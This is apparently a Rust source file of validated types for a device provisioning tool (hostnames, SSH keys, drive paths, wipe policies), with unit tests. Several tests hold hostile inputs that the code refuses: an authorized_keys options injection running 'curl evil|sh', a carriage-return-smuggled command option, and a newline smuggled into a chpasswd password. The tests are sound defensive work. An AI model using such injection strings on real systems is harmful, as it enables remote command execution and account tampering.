//! Beacon domain types - Single Source of Truth
//!
//! All types defined here are the canonical definitions.
//! Other modules re-export these types but NEVER redefine them.
//!
//! ## Type Safety Philosophy
//!
//! - All newtypes have PRIVATE fields (cannot be constructed unsafely)
//! - Validation happens at construction time
//! - Invalid states are impossible to represent
//! - Display implementations are human-readable

use serde::{Deserialize, Serialize};
use std::{fmt, path::PathBuf, str::FromStr};
use thiserror::Error;

// ============================================================================
// Re-exports from shared components
// ============================================================================

pub use storage_primitives::{ByteSize, PartitionSize};

// ============================================================================
// Validation Errors
// ============================================================================

#[derive(Error, Debug, Clone, PartialEq)]
pub enum ValidationError {
    #[error("hostname must be 1-253 characters, got {0}")]
    HostnameTooLong(usize),

    #[error("hostname contains invalid characters (allowed: alphanumeric, hyphen, dot)")]
    HostnameInvalidChars,

    #[error("hostname cannot start with hyphen or dot")]
    HostnameInvalidStart,

    #[error("SSH key must start with a key type such as ssh-ed25519, ssh-rsa or ecdsa-sha2-nistp256 (no options allowed)")]
    SshKeyInvalidPrefix,

    #[error("SSH key format invalid (needs a type and base64 key, no control characters)")]
    SshKeyInvalidFormat,

    #[error("SSH keys, line {line}: {reason}")]
    SshKeyLine { line: usize, reason: String },

    #[error("at least one SSH public key is required")]
    SshKeysEmpty,

    #[error("the console password and its repeat do not match")]
    ConsolePasswordMismatch,

    #[error("the console password must be at least {min} characters, got {got}")]
    ConsolePasswordTooShort { min: usize, got: usize },

    #[error("the console password cannot contain control characters")]
    ConsolePasswordControlChars,

    #[error("device path must start with /dev/, got: {0}")]
    DevicePathInvalidPrefix(String),

    #[error("device path cannot be empty")]
    DevicePathEmpty,

    #[error("not a whole NVMe disk such as /dev/nvme0n1: {0}")]
    NotAnNvmeDisk(String),

    #[error("not a drive fingerprint (16 hex digits): {0:?}")]
    InvalidFingerprint(String),

    #[error("Drive too small: {0}")]
    DriveToSmall(String),

    #[error("unknown unit type: {0}")]
    InvalidUnitType(String),
}

// ============================================================================
// Hostname (validated at construction)
// ============================================================================

/// Validated hostname
///
/// A hostname that has been validated to comply with DNS naming standards.
/// The inner field is private to ensure all construction goes through validation.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(transparent)]
pub struct Hostname(String);

impl Hostname {
    /// Create a new validated hostname
    ///
    /// # Validation Rules
    ///
    /// - Length: 1-253 characters
    /// - Characters: alphanumeric, hyphen, dot
    /// - Cannot start with hyphen or dot
    pub fn new(s: String) -> Result<Self, ValidationError> {
        // Validate length
        if s.is_empty() || s.len() > 253 {
            return Err(ValidationError::HostnameTooLong(s.len()));
        }

        // Validate characters
        if !s
            .chars()
            .all(|c| c.is_alphanumeric() || c == '-' || c == '.')
        {
            return Err(ValidationError::HostnameInvalidChars);
        }

        // Validate start character
        if s.starts_with('-') || s.starts_with('.') {
            return Err(ValidationError::HostnameInvalidStart);
        }

        Ok(Hostname(s))
    }

    /// Get the hostname as a string slice
    pub fn as_str(&self) -> &str {
        &self.0
    }
}

impl fmt::Display for Hostname {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.0)
    }
}

// ============================================================================
// SSH Public Key (validated at construction)
// ============================================================================

/// Validated SSH public key
///
/// An SSH public key that has been validated for basic format correctness.
/// The inner field is private to ensure validation.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(transparent)]
pub struct SshPublicKey(String);

/// The key types accepted as the first token of a public key line.
const ALLOWED_SSH_KEY_TYPES: [&str; 7] = [
    "ssh-ed25519",
    "ssh-rsa",
    "ecdsa-sha2-nistp256",
    "ecdsa-sha2-nistp384",
    "ecdsa-sha2-nistp521",
    "sk-ssh-ed25519@openssh.com",
    "sk-ecdsa-sha2-nistp256@openssh.com",
];

impl SshPublicKey {
    /// Create a new validated SSH public key
    ///
    /// # Validation Rules
    ///
    /// - The first token is exactly one of [`ALLOWED_SSH_KEY_TYPES`]. Anything
    ///   else there (for example `ecdsa-sha2-nistp256,command="..."`) would be
    ///   read by sshd as an options field, so it is refused.
    /// - The second token is non-empty base64 (`[A-Za-z0-9+/=]`).
    /// - No control characters anywhere (an embedded `\r` or NUL).
    /// - The rest of the line is an optional comment.
    pub fn new(s: String) -> Result<Self, ValidationError> {
        let trimmed = s.trim();

        if trimmed.chars().any(char::is_control) {
            return Err(ValidationError::SshKeyInvalidFormat);
        }

        let mut tokens = trimmed.split_whitespace();
        match tokens.next() {
            Some(t) if ALLOWED_SSH_KEY_TYPES.contains(&t) => {}
            _ => return Err(ValidationError::SshKeyInvalidPrefix),
        }
        match tokens.next() {
            Some(material)
                if material
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=')) => {}
            _ => return Err(ValidationError::SshKeyInvalidFormat),
        }

        Ok(SshPublicKey(trimmed.to_string()))
    }

    /// Type and key material: what identifies the key, ignoring the comment.
    fn identity(&self) -> (&str, &str) {
        let mut tokens = self.0.split_whitespace();
        (tokens.next().unwrap_or(""), tokens.next().unwrap_or(""))
    }

    /// Get the SSH key as a string slice
    pub fn as_str(&self) -> &str {
        &self.0
    }

    /// The key type (first word), e.g. `ssh-ed25519`.
    pub fn key_type(&self) -> &str {
        self.0.split_whitespace().next().unwrap_or("")
    }

    /// The trailing comment (everything after type and key), if any.
    pub fn comment(&self) -> Option<&str> {
        let mut rest = self.0.trim_start();
        for _ in 0..2 {
            rest = rest.trim_start().split_once(char::is_whitespace)?.1;
        }
        let rest = rest.trim();
        (!rest.is_empty()).then_some(rest)
    }
}

impl fmt::Display for SshPublicKey {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        // Don't print the whole key for security/readability
        let parts: Vec<&str> = self.0.split_whitespace().collect();
        if parts.len() >= 2 {
            write!(f, "{} {}...", parts[0], &parts[1][..20.min(parts[1].len())])
        } else {
            write!(f, "{}", self.0)
        }
    }
}

/// One or more validated SSH public keys (never empty, no duplicates).
///
/// Built from the form's textarea: one key per line.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(transparent)]
pub struct SshPublicKeys(Vec<SshPublicKey>);

impl SshPublicKeys {
    /// Parse text with one key per line. Lines are trimmed; blank lines and
    /// `#` comment lines are skipped; identical keys are kept once. A bad line
    /// is reported by its 1-based line number. An empty result is refused.
    pub fn parse(text: &str) -> Result<Self, ValidationError> {
        let mut keys: Vec<SshPublicKey> = Vec::new();
        for (index, line) in text.lines().enumerate() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let key =
                SshPublicKey::new(line.to_string()).map_err(|e| ValidationError::SshKeyLine {
                    line: index + 1,
                    reason: e.to_string(),
                })?;
            // Same key with a different comment counts as a duplicate; the
            // first one wins.
            if !keys.iter().any(|k| k.identity() == key.identity()) {
                keys.push(key);
            }
        }
        if keys.is_empty() {
            return Err(ValidationError::SshKeysEmpty);
        }
        Ok(SshPublicKeys(keys))
    }

    #[cfg(test)]
    pub fn as_slice(&self) -> &[SshPublicKey] {
        &self.0
    }

    /// The `authorized_keys` file content: one key per line, newline-terminated.
    pub fn authorized_keys_content(&self) -> String {
        self.0.iter().fold(String::new(), |mut out, key| {
            out.push_str(key.as_str());
            out.push('\n');
            out
        })
    }

    /// Count and each key's comment (or type when it has none), for logs and
    /// summaries.
    pub fn summary(&self) -> String {
        let each: Vec<&str> = self
            .0
            .iter()
            .map(|k| k.comment().unwrap_or_else(|| k.key_type()))
            .collect();
        format!("{} key(s): {}", self.0.len(), each.join(", "))
    }
}

/// Accepts the current list form, or the single string an older saved
/// configuration (`ssh_key`) held.
impl<'de> Deserialize<'de> for SshPublicKeys {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        #[derive(Deserialize)]
        #[serde(untagged)]
        enum Repr {
            Many(Vec<String>),
            One(String),
        }
        let text = match Repr::deserialize(deserializer)? {
            Repr::Many(keys) => keys.join("\n"),
            Repr::One(key) => key,
        };
        SshPublicKeys::parse(&text).map_err(serde::de::Error::custom)
    }
}

// ============================================================================
// Device Path (validated at construction)
// ============================================================================

/// Validated device path
///
/// A Linux device path that has been validated to start with /dev/.
/// The inner field is private to ensure validation.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(transparent)]
pub struct DevicePath(String);

impl DevicePath {
    /// Create a new validated device path
    ///
    /// # Validation Rules
    ///
    /// - Cannot be empty
    /// - Must start with /dev/
    pub fn new(path: impl Into<String>) -> Result<Self, ValidationError> {
        let path = path.into();

        if path.is_empty() {
            return Err(ValidationError::DevicePathEmpty);
        }

        if !path.starts_with("/dev/") {
            return Err(ValidationError::DevicePathInvalidPrefix(path));
        }

        Ok(DevicePath(path))
    }

    /// Get the device path as a string slice
    pub fn as_str(&self) -> &str {
        &self.0
    }

    pub(crate) fn as_path(&self) -> PathBuf {
        PathBuf::from_str(self.as_str())
            .expect("conversion from str to pathbuf should be infallible")
    }
}

impl fmt::Display for DevicePath {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.0)
    }
}

impl From<&str> for DevicePath {
    fn from(s: &str) -> Self {
        DevicePath::new(s).expect("DevicePath::from requires valid device path")
    }
}

// ============================================================================
// Mount Point
// ============================================================================

pub use node_profile::{DataPartition, DataSize, PartitionLabel};

/// The OS partitions: the beacon's own, the same on every node.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum OsMount {
    /// Boot partition (/boot) - FAT32, holds Pi firmware, kernel and cmdline.
    /// Mounted at /boot (as Void expects) so rpi-kernel/rpi-firmware packages
    /// write directly to it.
    Boot,
    /// Root filesystem (/)
    Root,
    /// Variable data (/var) - logs, journals
    Var,
}

impl OsMount {
    /// Every OS partition, in the order they are laid out.
    pub const ALL: [OsMount; 3] = [OsMount::Boot, OsMount::Root, OsMount::Var];

    pub const fn as_str(&self) -> &'static str {
        match self {
            OsMount::Boot => "/boot",
            OsMount::Root => "/",
            OsMount::Var => "/var",
        }
    }

    /// The partition and filesystem label: the same on every node, so lsblk output is
    /// recognizable.
    pub fn label(&self) -> PartitionLabel {
        let label = match self {
            OsMount::Boot => "boot",
            OsMount::Root => "root",
            OsMount::Var => "var",
        };
        PartitionLabel::new(label).expect("an OS label is a valid partition label")
    }

    /// The labels no node profile may claim.
    pub fn labels() -> Vec<PartitionLabel> {
        Self::ALL.iter().map(OsMount::label).collect()
    }

    /// Whether `label` (a GPT partition name or a filesystem label) is one of the OS
    /// partitions' labels. Every other label is data to protect, whoever declared it, on any
    /// drive (ADR-007 §5 and §8, Joakim, Ludwig question 1115).
    pub fn is_os_label(label: &str) -> bool {
        Self::ALL.iter().any(|os| os.label().as_str() == label)
    }
}

/// Where a partition is mounted: one of the beacon's OS partitions, or a data partition that
/// the node profiles declare (ADR-071). The beacon names no data partition itself.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum MountPoint {
    Os(OsMount),
    /// User data: never touched wholesale by provisioning, mounted `nofail`.
    Data(DataPartition),
}

impl MountPoint {
    /// Get the mount point as a string slice
    pub fn as_str(&self) -> &str {
        match self {
            MountPoint::Os(os) => os.as_str(),
            MountPoint::Data(data) => data.mount.as_str(),
        }
    }

    /// Whether this mount point holds user data (never to be touched wholesale
    /// by provisioning, and mounted `nofail`).
    pub const fn is_data(&self) -> bool {
        matches!(self, MountPoint::Data(_))
    }

    /// Get the mount point as a Path reference
    pub fn as_path(&self) -> &std::path::Path {
        std::path::Path::new(self.as_str())
    }

    /// The filesystem type: FAT32 for boot, ext4 for all others.
    pub const fn filesystem_type(&self) -> FilesystemType {
        match self {
            MountPoint::Os(OsMount::Boot) => FilesystemType::Fat32,
            MountPoint::Os(OsMount::Root | OsMount::Var) | MountPoint::Data(_) => {
                FilesystemType::Ext4
            }
        }
    }

    /// The partition and filesystem label.
    pub fn label(&self) -> PartitionLabel {
        match self {
            MountPoint::Os(os) => os.label(),
            MountPoint::Data(data) => data.label.clone(),
        }
    }
}

impl fmt::Display for MountPoint {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.as_str())
    }
}

impl AsRef<std::path::Path> for MountPoint {
    fn as_ref(&self) -> &std::path::Path {
        self.as_path()
    }
}

// ============================================================================
// Filesystem Type
// ============================================================================

/// Filesystem type for partitions
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum FilesystemType {
    /// FAT32 filesystem (boot partition)
    Fat32,
    /// ext4 filesystem (all other partitions)
    Ext4,
}

impl FilesystemType {
    /// Get the filesystem type string used by mkfs commands
    pub const fn as_str(&self) -> &'static str {
        match self {
            FilesystemType::Fat32 => "vfat",
            FilesystemType::Ext4 => "ext4",
        }
    }
}

impl fmt::Display for FilesystemType {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.as_str())
    }
}

// ============================================================================
// Unit Type
// ============================================================================

/// MDMA unit type selection
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum UnitType {
    Mdma909,
    Mdma101,
}

impl UnitType {
    pub const fn as_str(&self) -> &'static str {
        match self {
            UnitType::Mdma909 => "mdma-909",
            UnitType::Mdma101 => "mdma-101",
        }
    }

    #[allow(dead_code)] // Used in tests; intentionally available for future provisioning logic
    pub const fn requires_dual_nvme(&self) -> bool {
        matches!(self, UnitType::Mdma909)
    }
}

impl fmt::Display for UnitType {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.as_str())
    }
}

impl std::str::FromStr for UnitType {
    type Err = ValidationError;

    fn from_str(s: &str) -> Result<Self, Self::Err> {
        match s {
            "mdma-909" => Ok(UnitType::Mdma909),
            "mdma-101" => Ok(UnitType::Mdma101),
            _ => Err(ValidationError::InvalidUnitType(s.to_owned())),
        }
    }
}

// ============================================================================
// Provisioning Configuration
// ============================================================================

/// Minimum length (in characters) of the local console password.
pub const CONSOLE_PASSWORD_MIN_LEN: usize = 8;

/// The optional local console password for the `admin` user. A secret: `Debug`
/// is redacted, there is no `Display`/`Serialize`, and the memory is zeroed on
/// drop. Read it with [`ConsolePassword::expose`] only where it is applied.
#[derive(Clone)]
pub struct ConsolePassword(zeroize::Zeroizing<String>);

impl ConsolePassword {
    /// Validate the two submitted fields. Both empty means no password; else
    /// they must match, be at least [`CONSOLE_PASSWORD_MIN_LEN`] characters and
    /// contain no control characters (a newline would corrupt `chpasswd` input).
    pub fn parse(password: &str, repeat: &str) -> Result<Option<Self>, ValidationError> {
        if password.is_empty() && repeat.is_empty() {
            return Ok(None);
        }
        if password != repeat {
            return Err(ValidationError::ConsolePasswordMismatch);
        }
        let got = password.chars().count();
        if got < CONSOLE_PASSWORD_MIN_LEN {
            return Err(ValidationError::ConsolePasswordTooShort {
                min: CONSOLE_PASSWORD_MIN_LEN,
                got,
            });
        }
        if password.chars().any(char::is_control) {
            return Err(ValidationError::ConsolePasswordControlChars);
        }
        Ok(Some(ConsolePassword(zeroize::Zeroizing::new(
            password.to_owned(),
        ))))
    }

    /// The plaintext. Never log it or put it on a command line.
    pub fn expose(&self) -> &str {
        &self.0
    }
}

impl fmt::Debug for ConsolePassword {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("ConsolePassword(<redacted>)")
    }
}

impl PartialEq for ConsolePassword {
    fn eq(&self, other: &Self) -> bool {
        self.expose() == other.expose()
    }
}

/// Provisioning configuration submitted by user
///
/// All fields use validated newtypes to ensure correctness.
#[derive(Debug, Clone, PartialEq)]
pub struct ProvisionConfig {
    pub unit_type: UnitType,
    pub hostname: Hostname,
    pub ssh_keys: SshPublicKeys,
    /// Local console password for `admin`; `None` leaves the account without one.
    pub console_password: Option<ConsolePassword>,
    /// What to do with data already on the drive. Defaults to `Preserve`.
    pub existing_data: ExistingDataPolicy,
    /// What wifi the installed system gets.
    pub wifi: WifiSetup,
    /// A drive the plan does not use, which the user confirmed to wipe on its own (typed
    /// confirmation, bound to its fingerprint): its data would otherwise stop the run.
    pub wipe_other: Option<OtherDriveWipe>,
    /// With `WipeAll`: the fingerprint of the drives the user saw when confirming it. Stage 2
    /// refuses a `WipeAll` without it, or when the drives no longer match it.
    pub wipe_all_fingerprint: Option<DrivesFingerprint>,
}

/// The user's own confirmation to wipe a drive the plan does not use (Joakim, Ludwig question
/// 1135). Built only by the route, after the typed confirmation; stage 2 re-reads the drive and
/// refuses if its fingerprint changed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct OtherDriveWipe {
    pub device: NvmeDisk,
    /// The fingerprint of what the user saw on it, its identity included.
    pub fingerprint: DrivesFingerprint,
}

/// A whole NVMe disk, `/dev/nvme<c>n<n>`: never a partition, never another kind of device.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct NvmeDisk(DevicePath);

impl NvmeDisk {
    pub fn parse(path: &str) -> Result<Self, ValidationError> {
        let device = DevicePath::new(path)?;
        let name = path.strip_prefix("/dev/").unwrap_or_default();
        if crate::block_devices::is_nvme_disk_name(name) {
            Ok(NvmeDisk(device))
        } else {
            Err(ValidationError::NotAnNvmeDisk(path.to_string()))
        }
    }

    pub fn as_str(&self) -> &str {
        self.0.as_str()
    }
}

impl fmt::Display for NvmeDisk {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        self.0.fmt(f)
    }
}

/// The fingerprint of what drives hold, their identity included: 16 lowercase hex digits.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct DrivesFingerprint(String);

impl DrivesFingerprint {
    pub fn parse(text: &str) -> Result<Self, ValidationError> {
        if text.len() == 16 && text.chars().all(|c| matches!(c, '0'..='9' | 'a'..='f')) {
            Ok(DrivesFingerprint(text.to_string()))
        } else {
            Err(ValidationError::InvalidFingerprint(text.to_string()))
        }
    }

    pub(crate) fn of_hash(hash: u64) -> Self {
        DrivesFingerprint(format!("{hash:016x}"))
    }

    pub fn as_str(&self) -> &str {
        &self.0
    }
}

impl fmt::Display for DrivesFingerprint {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.0)
    }
}

/// Who a drive is, whatever path it has today: its namespace WWID and its controller serial
/// from sysfs (`/sys/block/<disk>/wwid`, `/sys/block/<disk>/device/serial`). At least one is
/// present; a drive with neither has no identity and is never fingerprinted.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub struct DriveIdentity {
    wwid: Option<String>,
    serial: Option<String>,
}

impl DriveIdentity {
    /// From the two sysfs files' contents, trimmed; blank ones count as absent.
    pub fn from_sysfs(wwid: Option<&str>, serial: Option<&str>) -> Option<Self> {
        let clean = |s: Option<&str>| {
            s.map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string)
        };
        let (wwid, serial) = (clean(wwid), clean(serial));
        (wwid.is_some() || serial.is_some()).then_some(DriveIdentity { wwid, serial })
    }
}

impl fmt::Display for DriveIdentity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match (&self.wwid, &self.serial) {
            (Some(w), Some(s)) => write!(f, "wwid {w}, serial {s}"),
            (Some(w), None) => write!(f, "wwid {w}"),
            (None, Some(s)) => write!(f, "serial {s}"),
            (None, None) => f.write_str("no identity"),
        }
    }
}

/// The wifi the installed system is given. Secrets stay out of `Debug`: the
/// form variant holds the derived key only, and the carried-over configuration
/// prints as a redacted summary.
#[derive(Debug, Clone, PartialEq)]
pub enum WifiSetup {
    /// No wifi is written. Previous wifi setup survives only when the root
    /// filesystem is kept.
    None,
    /// A network the user typed into the form (key already derived, never the
    /// passphrase). Explicit form fields always win over a carried-over
    /// configuration.
    FromForm(wifi_config::NetworkConfig),
    /// The beacon is running on the installed system's wifi and the form's wifi
    /// fields were blank: the staged `wpa_supplicant.conf` goes into the new
    /// install verbatim, so hand-added lines such as `freq_list` survive.
    CarriedOver(wifi_config::InstalledWifiConf),
}

/// What provisioning may do with data already on the NVMe drive(s).
///
/// The data partitions are never lost by accident: only `WipeAll` touches them,
/// and it must be chosen and confirmed by the user.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ExistingDataPolicy {
    /// Keep everything that is already on disk (default).
    #[default]
    Preserve,
    /// Reformat the OS partitions (boot, root, var) for a fresh install.
    /// The data partitions are never touched.
    ReinstallOs,
    /// Destroys ALL data on the target drive(s), data partitions included,
    /// and provisions a fresh layout. User-initiated only: the beacon route
    /// requires an explicit typed confirmation before it sets this.
    WipeAll,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::node_profiles::mdma_data;
    use pretty_assertions::assert_eq;
    use rstest::rstest;

    #[rstest]
    #[case("\"preserve\"", ExistingDataPolicy::Preserve)]
    #[case("\"reinstall_os\"", ExistingDataPolicy::ReinstallOs)]
    #[case("\"wipe_all\"", ExistingDataPolicy::WipeAll)]
    fn existing_data_policy_serde(#[case] json: &str, #[case] expected: ExistingDataPolicy) {
        let parsed: ExistingDataPolicy = serde_json::from_str(json).unwrap();
        assert_eq!(parsed, expected);
        assert_eq!(serde_json::to_string(&expected).unwrap(), json);
    }

    #[rstest]
    #[case("mdma-909", true)]
    #[case("test.example.com", true)]
    #[case("-invalid", false)]
    #[case("inv@lid", false)]
    #[case("", false)]
    fn hostname_validation(#[case] input: &str, #[case] expected_ok: bool) {
        let result = Hostname::new(input.to_string());
        assert_eq!(result.is_ok(), expected_ok);
    }

    #[test]
    fn ssh_key_validation() {
        let valid_key = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ user@host";
        assert!(SshPublicKey::new(valid_key.to_string()).is_ok());

        assert!(matches!(
            SshPublicKey::new("invalid key".to_string()),
            Err(ValidationError::SshKeyInvalidPrefix)
        ));
    }

    const KEY_A: &str = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA96k1y1Y1326DtI4csBGXSqu57wjNuBYEkyjUQ3uS7x owner@laptop";
    const KEY_B: &str = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ helper@host";

    #[test]
    fn ssh_keys_parse_one_key() {
        let keys = SshPublicKeys::parse(KEY_A).unwrap();
        assert_eq!(keys.as_slice().len(), 1);
        assert_eq!(keys.as_slice()[0].as_str(), KEY_A);
    }

    #[test]
    fn ssh_keys_parse_several_skipping_blank_and_comment_lines() {
        let text = format!("# owner\n{KEY_A}\r\n\n   \n  # helper\n  {KEY_B}  \n");
        let keys = SshPublicKeys::parse(&text).unwrap();
        let got: Vec<&str> = keys.as_slice().iter().map(SshPublicKey::as_str).collect();
        assert_eq!(got, vec![KEY_A, KEY_B]);
    }

    #[test]
    fn ssh_keys_drop_duplicates() {
        let text = format!("{KEY_A}\n{KEY_B}\n{KEY_A}\n");
        let keys = SshPublicKeys::parse(&text).unwrap();
        assert_eq!(keys.as_slice().len(), 2);
    }

    #[test]
    fn ssh_keys_bad_second_line_is_named() {
        let err = SshPublicKeys::parse(&format!("{KEY_A}\nnot a key\n")).unwrap_err();
        assert_eq!(
            err,
            ValidationError::SshKeyLine {
                line: 2,
                reason: ValidationError::SshKeyInvalidPrefix.to_string()
            }
        );
        assert!(err.to_string().contains("line 2"));
    }

    #[test]
    fn ssh_keys_line_number_counts_blank_and_comment_lines() {
        let err = SshPublicKeys::parse(&format!("# c\n\n{KEY_A}\nbad")).unwrap_err();
        assert!(matches!(err, ValidationError::SshKeyLine { line: 4, .. }));
    }

    #[rstest]
    #[case("")]
    #[case("\n  \n")]
    #[case("# only a comment\n")]
    fn ssh_keys_empty_is_refused(#[case] text: &str) {
        assert_eq!(
            SshPublicKeys::parse(text),
            Err(ValidationError::SshKeysEmpty)
        );
    }

    #[rstest]
    #[case::ecdsa_with_options(
        "ecdsa-sha2-nistp256,command=\"curl evil|sh\" ssh-ed25519 AAAAC3Nza x",
        ValidationError::SshKeyInvalidPrefix
    )]
    #[case::options_first("command=\"x\" ssh-ed25519 AAAA", ValidationError::SshKeyInvalidPrefix)]
    #[case::unknown_ecdsa_curve("ecdsa-sha2- AAAA", ValidationError::SshKeyInvalidPrefix)]
    #[case::embedded_cr(
        "ssh-ed25519 AAAA\rcommand=\"x\" y",
        ValidationError::SshKeyInvalidFormat
    )]
    #[case::non_base64("ssh-ed25519 AA\"AA x", ValidationError::SshKeyInvalidFormat)]
    #[case::missing_key("ssh-ed25519", ValidationError::SshKeyInvalidFormat)]
    fn ssh_key_injection_attempts_are_refused(
        #[case] line: &str,
        #[case] expected: ValidationError,
    ) {
        assert_eq!(SshPublicKey::new(line.to_string()), Err(expected));
    }

    #[rstest]
    #[case("ssh-ed25519 AAAA")]
    #[case("ecdsa-sha2-nistp384 AAAA+/== c")]
    #[case("sk-ssh-ed25519@openssh.com AAAA c")]
    #[case("sk-ecdsa-sha2-nistp256@openssh.com AAAA c")]
    fn ssh_key_allowed_types_are_accepted(#[case] line: &str) {
        assert!(SshPublicKey::new(line.to_string()).is_ok());
    }

    #[test]
    fn same_key_with_different_comments_is_written_once() {
        let keys = SshPublicKeys::parse(
            "ssh-ed25519 AAAAC3Nza first\nssh-rsa BBBB other\nssh-ed25519 AAAAC3Nza second\n",
        )
        .unwrap();
        assert_eq!(
            keys.authorized_keys_content(),
            "ssh-ed25519 AAAAC3Nza first\nssh-rsa BBBB other\n"
        );
    }

    #[test]
    fn authorized_keys_content_has_one_key_per_line() {
        let keys = SshPublicKeys::parse(&format!("{KEY_A}\n{KEY_B}")).unwrap();
        assert_eq!(
            keys.authorized_keys_content(),
            format!("{KEY_A}\n{KEY_B}\n")
        );
        assert_eq!(keys.summary(), "2 key(s): owner@laptop, helper@host");
    }

    #[test]
    fn ssh_key_comment_is_the_rest_of_the_line() {
        assert_eq!(
            SshPublicKey::new(KEY_A.into()).unwrap().comment(),
            Some("owner@laptop")
        );
        let bare = SshPublicKey::new("ssh-rsa AAAA".into()).unwrap();
        assert_eq!(bare.comment(), None);
    }

    #[test]
    fn old_single_key_config_still_loads() {
        // An older saved config held one key as a plain string.
        let old = serde_json::to_string(KEY_A).unwrap();
        let keys: SshPublicKeys = serde_json::from_str(&old).unwrap();
        assert_eq!(keys.as_slice().len(), 1);
        // The new form is a list.
        let new = serde_json::to_string(&keys).unwrap();
        let again: SshPublicKeys = serde_json::from_str(&new).unwrap();
        assert_eq!(again, keys);
        // Empty lists are refused on load too.
        assert!(serde_json::from_str::<SshPublicKeys>("[]").is_err());
    }

    #[rstest]
    #[case("/dev/nvme0n1", true)]
    #[case("/dev/sda1", true)]
    #[case("/not/a/device", false)]
    #[case("", false)]
    fn device_path_validation(#[case] path: &str, #[case] expected_ok: bool) {
        let result = DevicePath::new(path);
        assert_eq!(result.is_ok(), expected_ok);
    }

    #[rstest]
    #[case(MountPoint::Os(OsMount::Boot), "/boot", FilesystemType::Fat32, "boot")]
    #[case(MountPoint::Os(OsMount::Root), "/", FilesystemType::Ext4, "root")]
    #[case(MountPoint::Os(OsMount::Var), "/var", FilesystemType::Ext4, "var")]
    #[case(mdma_data("music"), "/music", FilesystemType::Ext4, "music")]
    #[case(mdma_data("metadata"), "/metadata", FilesystemType::Ext4, "metadata")]
    fn mount_point(
        #[case] mp: MountPoint,
        #[case] expected_path: &str,
        #[case] expected_fs: FilesystemType,
        #[case] expected_label: &str,
    ) {
        assert_eq!(mp.as_str(), expected_path);
        assert_eq!(mp.to_string(), expected_path);
        assert_eq!(mp.filesystem_type(), expected_fs);
        assert_eq!(mp.label().as_str(), expected_label);
    }

    #[rstest]
    #[case(MountPoint::Os(OsMount::Boot), false)]
    #[case(MountPoint::Os(OsMount::Root), false)]
    #[case(MountPoint::Os(OsMount::Var), false)]
    #[case(mdma_data("music"), true)]
    #[case(mdma_data("metadata"), true)]
    fn mount_point_is_data(#[case] mp: MountPoint, #[case] expected: bool) {
        assert_eq!(mp.is_data(), expected);
    }

    #[test]
    fn the_os_labels_are_the_beacons_own() {
        assert_eq!(
            OsMount::labels()
                .iter()
                .map(|l| l.as_str())
                .collect::<Vec<_>>(),
            ["boot", "root", "var"]
        );
    }

    /// The MDMA-303 layout is gone (Joakim, Ludwig question 986).
    #[test]
    fn the_303_unit_type_is_refused() {
        assert_eq!(
            "mdma-303".parse::<UnitType>(),
            Err(ValidationError::InvalidUnitType("mdma-303".into()))
        );
    }

    #[rstest]
    #[case(UnitType::Mdma909, "mdma-909")]
    #[case(UnitType::Mdma101, "mdma-101")]
    fn unit_type_display(#[case] unit: UnitType, #[case] expected: &str) {
        assert_eq!(unit.to_string(), expected);
        assert_eq!(unit.as_str(), expected);
    }

    #[rstest]
    #[case(UnitType::Mdma909, true)]
    #[case(UnitType::Mdma101, false)]
    fn unit_type_requires_dual_nvme(#[case] unit: UnitType, #[case] expected: bool) {
        assert_eq!(unit.requires_dual_nvme(), expected);
    }

    #[test]
    fn console_password_both_empty_means_none() {
        assert_eq!(ConsolePassword::parse("", ""), Ok(None));
    }

    #[test]
    fn console_password_mismatch_is_refused() {
        assert_eq!(
            ConsolePassword::parse("longenough1", "longenough2"),
            Err(ValidationError::ConsolePasswordMismatch)
        );
        assert_eq!(
            ConsolePassword::parse("longenough1", ""),
            Err(ValidationError::ConsolePasswordMismatch)
        );
    }

    #[test]
    fn console_password_too_short_is_refused() {
        assert_eq!(
            ConsolePassword::parse("short77", "short77"),
            Err(ValidationError::ConsolePasswordTooShort { min: 8, got: 7 })
        );
    }

    #[test]
    fn console_password_control_characters_are_refused() {
        assert_eq!(
            ConsolePassword::parse("longenough\nroot:x", "longenough\nroot:x"),
